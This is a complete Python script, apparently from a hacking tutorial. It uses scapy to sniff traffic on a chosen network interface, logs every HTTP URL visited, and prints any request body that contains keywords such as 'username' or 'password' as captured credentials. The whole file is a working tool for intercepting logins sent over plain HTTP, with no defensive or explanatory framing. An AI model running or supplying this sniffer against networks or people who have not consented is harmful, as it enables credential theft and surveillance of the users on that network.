#!/usr/bin/env python
import scapy.all as scapy
from scapy.layers import http
import argparse # Import argparse for command-line arguments

def sniff(interface):
    scapy.sniff(iface=interface, store=False, prn=process_sniffed_packet)

def geturl(packet):
    return packet[http.HTTPRequest].Host.decode('utf-8', 'ignore') + packet[http.HTTPRequest].Path.decode('utf-8', 'ignore')

def getlogininfo(packet):
    if packet.haslayer(scapy.Raw):
        load = packet[scapy.Raw].load.decode('utf-8', 'ignore')
        # raw code and load is where the login fields are present
        keywords = ['username', 'uname', 'login', 'user', 'password', 'pass']
        for keyword in keywords:
            if keyword in load:
                return load

def process_sniffed_packet(packet):
    if packet.haslayer(http.HTTPRequest):
        url = geturl(packet)
        print("HTTP Request >> " + url)  # get all the urls accesed
        login_info = getlogininfo(packet)
        if login_info:
            print("\n\n[+] Possible Usernames and Passwords > " + login_info + "\n\n")

def get_arguments():
    parser = argparse.ArgumentParser(description="Packet Sniffer Tool")
    parser.add_argument("-i", "--interface", dest="interface", help="Interface to sniff packets on.")
    options = parser.parse_args()
    if not options.interface:
        parser.error("[-] Please specify an interface, use --help for more info.")
    return options

# Main execution
options = get_arguments()
print(f"[+] Starting packet sniffer on interface: {options.interface}")
try:
    sniff(options.interface)
except KeyboardInterrupt:
    print("\n[-] Shutting down sniffer.")
except Exception as e:
    print(f"[-] An error occurred: {e}")